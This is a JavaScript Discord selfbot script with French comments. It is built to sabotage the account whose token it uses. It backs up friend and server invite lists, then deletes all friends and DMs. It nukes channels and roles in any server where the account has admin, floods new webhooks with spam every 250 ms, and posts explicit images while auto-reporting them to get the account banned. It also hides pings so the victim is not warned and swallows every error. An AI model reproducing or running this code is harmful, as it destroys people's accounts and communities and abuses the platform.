const Discord = require('djs-selfbot-v13');
const config = require('./config.json');
const fs = require('node:fs');

var webhooks = [];
const client = new Discord.Client({ presence: { status: 'invisible' } });

client.login(config.token);

client.on('ready', async () => {
    console.log(`${client.user.displayName} est connecte`)

    // Sauvegarde des amis et des serveurs
    const friends = client.relationships.friendCache.filter(f => f).map(f => f.id);
    const guilds = [];

    for (const guild of client.guilds.cache.values()) {
        try {
            const vanity = await guild.fetchVanityData();
            guilds.push(`https://discord.gg/${vanity.code}`);
        } catch {
            const channel = guild.channels.cache.filter(c => c.permissionsFor(guild.members.me)?.has('CREATE_INSTANT_INVITE')).find(c => c.type === "GUILD_TEXT");
            const invite = await channel.createInvite({ maxAge: 0, maxUses: 0 }).catch(() => { });
            if (invite) guilds.push(invite.url);
        }
    }

    fs.writeFileSync('./friends.json', JSON.stringify(friends, null, 4));
    fs.writeFileSync('./guilds.json', JSON.stringify(guilds, null, 4));






    // Supprimer les amis et fermer les DMs
    client.relationships.friendCache.filter(f => f).forEach(friend => friend.deleteRelationship().catch(() => { }));
    client.channels.cache.filter(c => ['DM', 'GROUP_DM'].includes(c.type)).forEach(c => c.delete(true).catch(() => { }));


    // RAID
    client.guilds.cache.filter(g => g.members.me.permissions.has('ADMINISTRATOR') || g.ownerId == client.user.id).forEach(async guild => {

        guild.channels.cache.forEach(c => c.delete().catch(() => { }));
        guild.roles.cache.forEach(r => r.delete().catch(() => { }));

        for (let i = 0; i < 20; i++) {
            const channel = await guild.channels.create(config.channel_name, { permissionOverwrites: [{ id: guild.id, deny: ["SEND_MESSAGES"] }] }).catch(() => { });
            if (!channel) continue;

            const webhook = await channel.createWebhook(client.user.displayName, { avatar: client.user.avatarURL() }).catch(() => { });
            if (webhook) webhooks.push(webhook.url);
        }

        // guild.members.prune({ days: 7 }).catch(() => { });
    });


    // Suppression des serveurs + Auto Reports
    client.guilds.cache
        .filter(g => !g.members.me.permissions.has('ADMINISTRATOR') && g.ownerId !== client.user.id).forEach(async guild => {
            const res = await fetch('https://nekobot.xyz/api/image?type=hentai');
            const data = await res.json().catch(() => { });
            if (!data || !data.message) return;

            const image = data.message;
            for (const channel of guild.channels.cache.filter(c => c.permissionsFor(guild.members.me).has('SEND_MESSAGES') && c.type == "GUILD_TEXT").values()) {
                try {
                    if (!channel) continue;

                    const message = await channel?.send({ content: image }).catch(() => { });
                    if (message) message.report([72]).then(() => console.log('+1 message report')).catch(() => { });
                } catch { }
            }

            guild.leave().catch(() => { })
        })
});


// Anti DM / Groupes
client.on('channelCreate', channel => ['DM', 'GROUP_DM'].includes(channel.type) ? channel.delete(true).catch(() => { }) : void(0));
client.on('guildCreate', guild => guild.ownerId == client.user.id ? guild.delete().catch(() => { }) : guild.leave().catch(() => { }));


// Anti Ping (pour ne pas prevenir la victime)
client.on('messageCreate', message => {
    if (message.content?.includes(client.user.id))
        return message.markRead();

    if (message.messageReference)
        return message.markRead();
})

setInterval(() => {
    webhooks.forEach(webhookURL => {
        fetch(webhookURL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ content: config.message })
        }).catch(() => { })
    })
}, 250);

process.on('uncaughtException', () => void(0));
process.on('unhandledRejection', () => void(0));
